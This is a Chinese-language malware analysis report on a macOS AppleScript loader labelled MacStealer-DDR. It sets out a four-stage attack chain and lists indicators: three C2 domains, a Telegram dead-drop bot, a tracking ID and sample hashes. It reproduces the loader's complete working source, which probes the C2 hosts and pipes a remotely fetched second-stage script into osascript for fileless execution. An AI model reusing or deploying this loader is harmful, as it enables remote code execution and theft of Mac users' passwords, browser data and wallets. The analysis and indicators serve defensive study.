# [sample] MacStealer_AppleScript_TelegramDDR_1280cb0d（2026 Chrome/145 三域名轮询与 Telegram Bot 死信箱无文件 AppleScript 加载器）

* **攻击类型**：密码框诱导（前端无文件投递链） · AppleScript 三域容灾 + Telegram 死信箱动态解析 C2 并管道拉取二阶段载荷
* **活跃时间与地区**：2026 年（脚本硬编码伪造 `Chrome/145.1.4.11` User-Agent） · 在野捕获（MalwareBazaar 本地 macOS 样本池；原档案未披露具体发案数、感染量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer-DDR`（AppleScript 无文件分阶段加载器）
  * **候选 C2 域名**：`9sxgrev.pro`、`axj0tw9.lol`、`jnoaxfwe.info`
  * **Telegram 死信箱（DDR）节点**：`https://t.me/ax03bot`
  * **追踪标识与伪装特征**：`TXID = 762d227e1cebd570408c6fd705b2f771`；伪造 User-Agent `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.67 (KHTML, like Gecko) Chrome/145.1.4.11 Safari/537.67`
  * **核心载荷 SHA-256**：`1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c`（`1,624` 字节明文 `.applescript`）
  * **外层归档 SHA-256**：`dc71b14454484175dd3cd20cbfc824324338e30b3b1795681fdc70cf77d63a35`（`1,018` 字节 ZIP）
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DDR_1280cb0d807a_1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.zip`；解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DDR_1280cb0d807ad5bc.applescript`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：静默脚本投递与启动

* **行为序列与强迫交互**：
  1. 攻击者以 `1,624` 字节纯明文 AppleScript（文件首行注释为 `#Malware, beware!`）作为前端分阶段加载器，在 MacStealer 生态中常经由伪装 DMG、终端命令诱导或脚本运行器触发执行。
  2. 脚本自身不引入任何图形界面窗口或本地二进制文件，仅依赖 macOS 原生 `osascript` / Script Editor 解释执行，并调用 `/usr/bin/curl` 完成全部网络探测与二阶段获取。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露本阶段具体话术（加载器自身完全静默运行，外层投递诱饵不在脚本字节内）。

#### 阶段 2：三域名顺序探活与 Telegram 死信箱容灾解析

* **行为序列与强迫交互**：
  1. 启动后，脚本调用 `find_active_c2()` 依次遍历 `C2_CANDIDATES` 列表中的三个备用域名：`9sxgrev.pro` → `axj0tw9.lol` → `jnoaxfwe.info`。
  2. 脚本对每个候选域名发起带伪装 `Chrome/145.1.4.11` User-Agent 的 HTTPS POST 请求（`-d "check"`，连接超时 5 秒、总超时 10 秒），一旦返回 `"success"` 即锁定为当前活动 `ACTIVE_C2`。
  3. 若三枚主域名均被封禁或不可达，脚本转入兜底分支：请求 Telegram 机器人页面 `https://t.me/ax03bot`，通过 `sed` 正则提取页面 `<span dir="auto">...</span>` 中的频道标题文本作为新 C2 域名，并再次发送 `"check"` 校验是否返回 `"success"`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（网络探测与 Telegram 死信箱解析均在后台静默执行）。

#### 阶段 3：无文件管道拉取二阶段模块并拉起假密码弹窗

* **行为序列与强迫交互**：
  1. 确认 `ACTIVE_C2` 存活后，脚本构造请求参数 `txid=762d227e1cebd570408c6fd705b2f771&bmodule`，通过 `curl --retry 3 --retry-delay 2 -X POST` 拉取远端二阶段脚本，并将响应体直接通过 Unix 管道送入 `| osascript` 在内存中解释执行，全程不向磁盘写入二阶段文件。
  2. 在 MacStealer 同家族链条中，经 `osascript` 管道执行的二阶段模块通常在用户尚未见到任何真实应用主界面时，先行弹出仿冒 `System Preferences` 或浏览器/安全组件修复名义的模态密码框，诱导用户输入 macOS 登录密码。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露二阶段弹窗的逐字文案（弹窗逻辑属于远端动态下发的 `bmodule` 内容，静态前端脚本仅负责 `curl | osascript` 拉取执行）。

![阶段 3 实景（同家族行为序列参照 · 前置 `System Preferences` 模态密码框）：同家族二阶段脚本经 `osascript` 拉起灰色系统风格弹窗，含橙色挂锁图标与“System Preferences wants to make changes. Type your password to allow this.”提示，下方仅设密码输入框与 OK 按钮](../../../../assets/samples/macos/ref_lab_jamf_syspref_single_ok_pwd.png)

#### 阶段 4：窃密收割与假兼容性报错退场掩护

* **行为序列与强迫交互**：
  1. 同家族二阶段模块借助套取到的登录密码解密钥匙串，并批量采集浏览器凭据、Cookie 及加密货币钱包数据，按 `TXID` 标识受害会话回传至活动 C2。
  2. 为消除受害者对程序“毫无反应”的怀疑，同家族序列常在后台完成打包外传后，在前台故意弹出伪造的“文件因兼容性问题无法打开 / 缺少组件或扩展”报错页或弹窗，掩盖窃密事实。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露本阶段具体话术（窃密及退场报错均位于动态下发的二阶段模块中）。

![阶段 4 实景（同家族行为序列参照 · 假“版本不兼容/缺少组件”报错退场画面）：同序列在后台完成数据回传后展示伪造兼容性报错提示，称文件因缺少组件或扩展无法打开，诱导用户按提示操作或放弃排查，借此掩盖静默窃密过程](../../../../assets/samples/macos/ref_lab_darktrace_fake_compat_error.png)

---

### 真实样本静态逆向与代码对抗特征

* **完整明文 AppleScript 加载器源码（`1,624` 字节）**：样本未经过加密或混淆包装，直接包含三域探活、Telegram 死信箱（Dead Drop Resolver）解析与 `curl | osascript` 无文件管道核心代码：

```applescript
#Malware, beware!
property C2_CANDIDATES : {¬
	"9sxgrev.pro", ¬
	"axj0tw9.lol", ¬
	"jnoaxfwe.info" ¬
}

property ACTIVE_C2 : ""
property TXID : "762d227e1cebd570408c6fd705b2f771"
property USER_AGENT : "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.67 (KHTML, like Gecko) Chrome/145.1.4.11 Safari/537.67"

on find_active_c2()
	repeat with domain in C2_CANDIDATES
		set url to "https://" & (contents of domain) & "/"
		try
			set response to do shell script ¬
				"/usr/bin/curl -H " & quoted form of USER_AGENT & ¬
				" -d \"check\" --connect-timeout 5 --max-time 10 " & quoted form of url
			if response is "success" then
				set ACTIVE_C2 to url
				return true
			end if
		end try
	end repeat

	try
		set telegram_title to do shell script ¬
			"curl -s --connect-timeout 5 --max-time 10 https://t.me/ax03bot | " & ¬
			"sed -n 's/.*<span dir=\"auto\">\([^<]*\)<\/span>.*/\1/p'"
		set url to "https://" & telegram_title & "/"
		set response to do shell script ¬
			"/usr/bin/curl -H " & quoted form of USER_AGENT & ¬
			" -d \"check\" --connect-timeout 5 --max-time 10 " & quoted form of url
		if response is "success" then
			set ACTIVE_C2 to url
			return true
		end if
	end try
	return false
end find_active_c2

if find_active_c2() then
	set command to ¬
		"curl --connect-timeout 5 --max-time 10 " & ¬
		"--retry 3 --retry-delay 2 " & ¬
		"-X POST " & quoted form of ACTIVE_C2 & " " & ¬
		"-H " & quoted form of USER_AGENT & " " & ¬
		"-d " & quoted form of ("txid=" & TXID & "&bmodule") & ¬
		" | osascript"
	set result to do shell script command
end if
```

* **静态边界与对抗要点**：
  * **无文件抗取证**：前端不向磁盘落地二阶段载荷，全靠内存管道直接将服务端响应送入 `osascript` 执行，传统基于落盘可执行文件特征的检测无法直接看到 `bmodule` 本体。
  * **静态可观测边界**：该 `1,624` 字节脚本自身不包含任何 `display dialog` 假密码弹窗文本、本地钥匙串读取或持久化代码，实际 UI 诱骗与窃密能力取决于 C2 返回的二阶段 `bmodule` 载荷。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于 MalwareBazaar 在野捕获实样及关联事件整理）。
* **真实下载样本**：
  * 核心载荷 SHA-256：`1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c`（外层归档 SHA-256：`dc71b14454484175dd3cd20cbfc824324338e30b3b1795681fdc70cf77d63a35`）
  * 本地归档与载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DDR_1280cb0d807a_1280cb0d807ad5bcfcc45bd65fba3c30eb9cd928adbacbfee99b38908cf2cb7c.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DDR_1280cb0d807ad5bc.applescript`
